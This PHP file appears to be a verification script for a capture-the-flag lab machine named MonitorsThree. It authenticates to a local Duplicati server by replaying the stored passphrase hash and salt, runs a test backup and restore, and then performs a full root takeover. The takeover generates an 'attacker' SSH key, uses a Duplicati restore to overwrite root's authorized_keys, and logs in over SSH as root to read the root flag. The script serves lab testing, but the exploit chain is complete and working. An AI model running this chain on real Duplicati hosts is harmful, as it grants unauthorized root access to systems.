<?php
declare(strict_types=1);

$serverHash = getenv('DUPLICATI_SERVER_PASSPHRASE') ?: '';
$serverSalt = getenv('DUPLICATI_SERVER_PASSPHRASE_SALT') ?: '';
if ($serverHash === '' || $serverSalt === '') {
    fwrite(STDERR, "Missing Duplicati server authentication material\n");
    exit(1);
}

$base = 'http://127.0.0.1:8200';
$cookieFile = tempnam('/tmp', 'monitorsthree-restore-cookie-');
$nonceId = bin2hex(random_bytes(4));
$sourceDir = '/source/tmp/monitorsthree-restore-' . $nonceId;
$targetDir = $sourceDir . '-target';
$backupDir = $sourceDir . '-backup';
$sourceFile = $sourceDir . '/restore-check.txt';
$restoredFile = $targetDir . '/restore-check.txt';
$marker = 'MONITORSTHREE_DUPLICATI_RESTORE_OK_' . $nonceId;
$backupId = null;

function duplicatiRequest(string $method, string $path, ?string $body = null, array $headers = []): string
{
    global $base, $cookieFile;
    $handle = curl_init($base . $path);
    curl_setopt_array($handle, [
        CURLOPT_RETURNTRANSFER => true,
        CURLOPT_COOKIEJAR => $cookieFile,
        CURLOPT_COOKIEFILE => $cookieFile,
        CURLOPT_FOLLOWLOCATION => true,
        CURLOPT_CONNECTTIMEOUT => 5,
        CURLOPT_TIMEOUT => 30,
        CURLOPT_CUSTOMREQUEST => $method,
        CURLOPT_HTTPHEADER => $headers,
        CURLOPT_POSTFIELDS => $body,
    ]);
    $response = curl_exec($handle);
    $status = (int) curl_getinfo($handle, CURLINFO_HTTP_CODE);
    $error = curl_error($handle);
    curl_close($handle);
    if ($response === false || $status < 200 || $status >= 400) {
        throw new RuntimeException("$method $path failed with HTTP $status: $error " . substr((string) $response, 0, 500));
    }
    return (string) $response;
}

function duplicatiCookie(string $name): string
{
    global $cookieFile;
    $lines = is_file($cookieFile) ? file($cookieFile, FILE_IGNORE_NEW_LINES | FILE_SKIP_EMPTY_LINES) : [];
    $value = '';
    foreach ($lines ?: [] as $line) {
        if (str_starts_with($line, '#HttpOnly_')) {
            $line = substr($line, 10);
        } elseif (str_starts_with($line, '#')) {
            continue;
        }
        $parts = explode("\t", $line);
        if (count($parts) >= 7 && $parts[5] === $name) {
            $value = rawurldecode($parts[6]);
        }
    }
    if ($value === '') {
        throw new RuntimeException("Missing Duplicati cookie: $name");
    }
    return $value;
}

function duplicatiJson(string $body, string $context): array
{
    try {
        $value = json_decode(preg_replace('/^\\xEF\\xBB\\xBF/', '', $body), true, 512, JSON_THROW_ON_ERROR);
    } catch (Throwable $error) {
        throw new RuntimeException("Invalid JSON from $context: " . substr($body, 0, 500), 0, $error);
    }
    if (!is_array($value)) {
        throw new RuntimeException("Unexpected JSON response from $context");
    }
    return $value;
}

try {
    duplicatiRequest('GET', '/');
    $xsrf = duplicatiCookie('xsrf-token');
    $nonceResponse = duplicatiJson(duplicatiRequest(
        'POST',
        '/login.cgi',
        http_build_query(['get-nonce' => '1']),
        [
            'Content-Type: application/x-www-form-urlencoded',
            'X-XSRF-Token: ' . $xsrf,
            'X-Requested-With: XMLHttpRequest',
        ]
    ), 'nonce endpoint');

    $nonce = base64_decode((string) ($nonceResponse['Nonce'] ?? ''), true);
    $storedHash = base64_decode($serverHash, true);
    $salt = base64_decode($serverSalt, true);
    if ($nonce === false || $storedHash === false || strlen($storedHash) !== 32 || $salt === false || strlen($salt) !== 32) {
        throw new RuntimeException('Invalid Base64 SHA-256 authentication material');
    }
    if (!isset($nonceResponse['Salt']) || !hash_equals($serverSalt, (string) $nonceResponse['Salt'])) {
        throw new RuntimeException('Nonce response salt does not match the current server database');
    }

    $answer = base64_encode(hash('sha256', $nonce . $storedHash, true));
    duplicatiRequest('POST', '/login.cgi', http_build_query(['password' => $answer]), [
        'Content-Type: application/x-www-form-urlencoded',
        'X-XSRF-Token: ' . duplicatiCookie('xsrf-token'),
        'X-Requested-With: XMLHttpRequest',
    ]);
    if (duplicatiCookie('session-auth') === '') {
        throw new RuntimeException('Duplicati did not issue an authenticated session cookie');
    }

    $apiHeaders = [
        'Content-Type: application/json',
        'X-XSRF-Token: ' . duplicatiCookie('xsrf-token'),
        'X-Requested-With: XMLHttpRequest',
    ];
    $backups = duplicatiJson(duplicatiRequest('GET', '/api/v1/backups', null, $apiHeaders), 'backups API');
    $originalFound = false;
    foreach ($backups as $item) {
        if (($item['Backup']['Name'] ?? '') === 'Cacti 1.2.26 Backup') {
            $originalFound = true;
            break;
        }
    }
    if (!$originalFound) {
        throw new RuntimeException('Original Cacti backup profile is missing');
    }

    foreach ([$sourceDir, $targetDir, $backupDir] as $directory) {
        if (!mkdir($directory, 0755, true) && !is_dir($directory)) {
            throw new RuntimeException("Could not create $directory");
        }
    }
    if (file_put_contents($sourceFile, $marker . "\n") === false) {
        throw new RuntimeException('Could not create the temporary backup source file');
    }

    $backupData = [
        'Backup' => [
            'Name' => 'MonitorsThree Restore Smoke ' . $nonceId,
            'Description' => 'Temporary backup used by the isolated restore smoke test',
            'Tags' => [],
            'TargetURL' => 'file://' . $backupDir . '/',
            'Sources' => [$sourceFile],
            'Settings' => [
                ['Name' => '--no-encryption', 'Value' => 'true', 'Filter' => ''],
            ],
            'Filters' => [],
            'Metadata' => (object) [],
        ],
        'Schedule' => null,
        'IsUnencryptedOrPassphraseStored' => true,
    ];
    $created = duplicatiJson(duplicatiRequest(
        'POST',
        '/api/v1/backups',
        json_encode($backupData, JSON_THROW_ON_ERROR),
        $apiHeaders
    ), 'create backup API');
    $backupId = (string) ($created['ID'] ?? $created['Id'] ?? '');
    if ($backupId === '') {
        throw new RuntimeException('Create backup API returned no backup ID: ' . json_encode($created));
    }

    duplicatiRequest('POST', '/api/v1/backup/' . rawurlencode($backupId) . '/run', '', [
        'Content-Type: application/x-www-form-urlencoded',
        'X-XSRF-Token: ' . duplicatiCookie('xsrf-token'),
        'X-Requested-With: XMLHttpRequest',
    ]);

    $backupReady = false;
    $deadline = time() + 180;
    while (time() < $deadline) {
        $active = duplicatiJson(duplicatiRequest(
            'GET',
            '/api/v1/backup/' . rawurlencode($backupId) . '/isactive',
            null,
            $apiHeaders
        ), 'backup activity API');
        $archives = glob($backupDir . '/duplicati-*.dlist.zip') ?: [];
        if (($active['Active'] ?? true) === false && count($archives) > 0) {
            $backupReady = true;
            break;
        }
        sleep(1);
    }
    if (!$backupReady) {
        throw new RuntimeException('Duplicati did not finish the temporary backup within 180 seconds');
    }

    duplicatiRequest(
        'POST',
        '/api/v1/backup/' . rawurlencode($backupId) . '/restore',
        http_build_query([
            'paths' => '',
            'time' => 'now',
            'restore-path' => $targetDir,
            'overwrite' => 'true',
            'permissions' => 'false',
            'skip-metadata' => 'false',
        ]),
        [
            'Content-Type: application/x-www-form-urlencoded',
            'X-XSRF-Token: ' . duplicatiCookie('xsrf-token'),
            'X-Requested-With: XMLHttpRequest',
        ]
    );

    $restoreReady = false;
    $deadline = time() + 180;
    while (time() < $deadline) {
        clearstatcache(true, $restoredFile);
        if (is_file($restoredFile) && trim((string) file_get_contents($restoredFile)) === $marker) {
            $restoreReady = true;
            break;
        }
        sleep(1);
    }
    if (!$restoreReady) {
        throw new RuntimeException('Duplicati did not restore the temporary source file to the requested directory');
    }

    $rootKeyDir = '/tmp/monitorsthree-root-key-' . $nonceId;
    $rootPrivateKey = $rootKeyDir . '/attacker';
    $rootPublicKeyFile = $rootPrivateKey . '.pub';
    $rootKeySource = '/source/tmp/authorized_keys';
    $rootBackupDir = '/source/tmp/monitorsthree-rootkey-backup-' . $nonceId;
    $rootAuthorizedKeys = '/source/root/.ssh/authorized_keys';
    $originalAuthorizedKeys = (string) file_get_contents($rootAuthorizedKeys);

    if (!mkdir($rootKeyDir, 0700, true) || !mkdir($rootBackupDir, 0755, true)) {
        throw new RuntimeException('Could not create the root-key restore test directories');
    }
    $keyCommand = 'ssh-keygen -q -t ed25519 -N ' . escapeshellarg('') .
        ' -C ' . escapeshellarg('monitorsthree-root-restore-smoke') .
        ' -f ' . escapeshellarg($rootPrivateKey) . ' 2>&1';
    exec($keyCommand, $keyOutput, $keyStatus);
    if ($keyStatus !== 0 || !is_file($rootPrivateKey) || !is_file($rootPublicKeyFile)) {
        throw new RuntimeException('Could not generate the temporary root SSH keypair: ' . implode("\n", $keyOutput));
    }
    chmod($rootPrivateKey, 0600);
    $rootPublicKey = trim((string) file_get_contents($rootPublicKeyFile));
    if ($rootPublicKey === '' || file_put_contents($rootKeySource, $rootPublicKey . "\n") === false) {
        throw new RuntimeException('Could not place the player public key in the Marcus-writable upload path');
    }
    chmod($rootKeySource, 0600);
    if (!chown($rootKeySource, 'marcus') || !chgrp($rootKeySource, 'marcus')) {
        throw new RuntimeException('Could not assign the uploaded public key to Marcus');
    }

    $rootBackupData = [
        'Backup' => [
            'Name' => 'MonitorsThree Root Key Restore ' . $nonceId,
            'Description' => 'Player-controlled public key backup used to verify the root SSH restore path',
            'Tags' => [],
            'TargetURL' => 'file://' . $rootBackupDir . '/',
            'Sources' => [$rootKeySource],
            'Settings' => [
                ['Name' => '--no-encryption', 'Value' => 'true', 'Filter' => ''],
            ],
            'Filters' => [],
            'Metadata' => (object) [],
        ],
        'Schedule' => null,
        'IsUnencryptedOrPassphraseStored' => true,
    ];
    $rootCreated = duplicatiJson(duplicatiRequest(
        'POST',
        '/api/v1/backups',
        json_encode($rootBackupData, JSON_THROW_ON_ERROR),
        $apiHeaders
    ), 'root-key backup creation API');
    $rootBackupId = (string) ($rootCreated['ID'] ?? $rootCreated['Id'] ?? '');
    if ($rootBackupId === '') {
        throw new RuntimeException('Duplicati did not return an ID for the root-key backup');
    }

    duplicatiRequest('POST', '/api/v1/backup/' . rawurlencode($rootBackupId) . '/run', '', [
        'Content-Type: application/x-www-form-urlencoded',
        'X-XSRF-Token: ' . duplicatiCookie('xsrf-token'),
        'X-Requested-With: XMLHttpRequest',
    ]);
    $rootBackupReady = false;
    $deadline = time() + 180;
    while (time() < $deadline) {
        $active = duplicatiJson(duplicatiRequest(
            'GET',
            '/api/v1/backup/' . rawurlencode($rootBackupId) . '/isactive',
            null,
            $apiHeaders
        ), 'root-key backup activity API');
        $archives = glob($rootBackupDir . '/duplicati-*.dlist.zip') ?: [];
        if (($active['Active'] ?? true) === false && count($archives) > 0) {
            $rootBackupReady = true;
            break;
        }
        sleep(1);
    }
    if (!$rootBackupReady) {
        throw new RuntimeException('Duplicati did not complete the player public-key backup');
    }

    $rootRestore = duplicatiJson(duplicatiRequest(
        'POST',
        '/api/v1/backup/' . rawurlencode($rootBackupId) . '/restore',
        http_build_query([
            'paths' => '',
            'time' => 'now',
            'restore-path' => '/source/root/.ssh',
            'overwrite' => 'true',
            'permissions' => 'false',
            'skip-metadata' => 'false',
        ]),
        [
            'Content-Type: application/x-www-form-urlencoded',
            'X-XSRF-Token: ' . duplicatiCookie('xsrf-token'),
            'X-Requested-With: XMLHttpRequest',
        ]
    ), 'root authorized_keys restore API');
    $restoreTaskId = (string) ($rootRestore['TaskID'] ?? '');
    if ($restoreTaskId === '') {
        throw new RuntimeException('Duplicati did not return a task ID for the root authorized_keys restore');
    }

    $rootRestoreReady = false;
    $deadline = time() + 180;
    while (time() < $deadline) {
        $task = duplicatiJson(duplicatiRequest(
            'GET',
            '/api/v1/task/' . rawurlencode($restoreTaskId),
            null,
            $apiHeaders
        ), 'root authorized_keys restore task');
        if (($task['Status'] ?? '') === 'Failed') {
            throw new RuntimeException('Duplicati root authorized_keys restore failed: ' . ($task['ErrorMessage'] ?? 'unknown error'));
        }
        clearstatcache(true, $rootAuthorizedKeys);
        if (($task['Status'] ?? '') === 'Completed' &&
            is_file($rootAuthorizedKeys) &&
            hash_equals($rootPublicKey, trim((string) file_get_contents($rootAuthorizedKeys)))) {
            $rootRestoreReady = true;
            break;
        }
        sleep(1);
    }
    if (!$rootRestoreReady) {
        throw new RuntimeException('The attacker public key was not restored to root authorized_keys');
    }

    $sshCommand = 'ssh -o BatchMode=yes -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null' .
        ' -o PasswordAuthentication=no -o IdentitiesOnly=yes -i ' . escapeshellarg($rootPrivateKey) .
        ' root@127.0.0.1 ' . escapeshellarg('id -un && cat /root/root.txt') . ' 2>/dev/null';
    exec($sshCommand, $rootSshOutput, $rootSshStatus);
    $flags = json_decode((string) file_get_contents('/etc/monitorsthree/flags.json'), true);
    $expectedRootFlag = (string) ($flags['flags']['root'] ?? '');
    if ($rootSshStatus !== 0 || count($rootSshOutput) < 2 ||
        trim($rootSshOutput[0]) !== 'root' ||
        $expectedRootFlag === '' ||
        !hash_equals($expectedRootFlag, trim(implode("\n", array_slice($rootSshOutput, 1))))) {
        throw new RuntimeException('The restored attacker key did not obtain root SSH and read the Root Flag: ' . implode("\n", $rootSshOutput));
    }

    echo "PASS: Duplicati restored the player public key to root authorized_keys; SSH returned root and the exact Root Flag\n";
    echo "PASS: Duplicati authenticated backup API, local backup execution and file restore\n";
} catch (Throwable $error) {
    fwrite(STDERR, 'FAIL: ' . $error->getMessage() . "\n");
    exit(1);
} finally {
    @unlink($sourceFile);
    @unlink($restoredFile);
    @unlink($cookieFile);
    if (isset($rootAuthorizedKeys, $originalAuthorizedKeys)) {
        file_put_contents($rootAuthorizedKeys, $originalAuthorizedKeys);
        chmod($rootAuthorizedKeys, 0600);
        @chown($rootAuthorizedKeys, 'root');
        @chgrp($rootAuthorizedKeys, 'root');
    }
    if (isset($rootKeySource)) {
        @unlink($rootKeySource);
    }
    if (isset($rootKeyDir) && is_dir($rootKeyDir)) {
        $items = new RecursiveIteratorIterator(
            new RecursiveDirectoryIterator($rootKeyDir, FilesystemIterator::SKIP_DOTS),
            RecursiveIteratorIterator::CHILD_FIRST
        );
        foreach ($items as $item) {
            $item->isDir() ? @rmdir($item->getPathname()) : @unlink($item->getPathname());
        }
        @rmdir($rootKeyDir);
    }
    foreach ([$sourceDir, $targetDir, $backupDir, $rootBackupDir ?? ''] as $directory) {
        if (is_dir($directory)) {
            $items = new RecursiveIteratorIterator(
                new RecursiveDirectoryIterator($directory, FilesystemIterator::SKIP_DOTS),
                RecursiveIteratorIterator::CHILD_FIRST
            );
            foreach ($items as $item) {
                $item->isDir() ? @rmdir($item->getPathname()) : @unlink($item->getPathname());
            }
            @rmdir($directory);
        }
    }
}
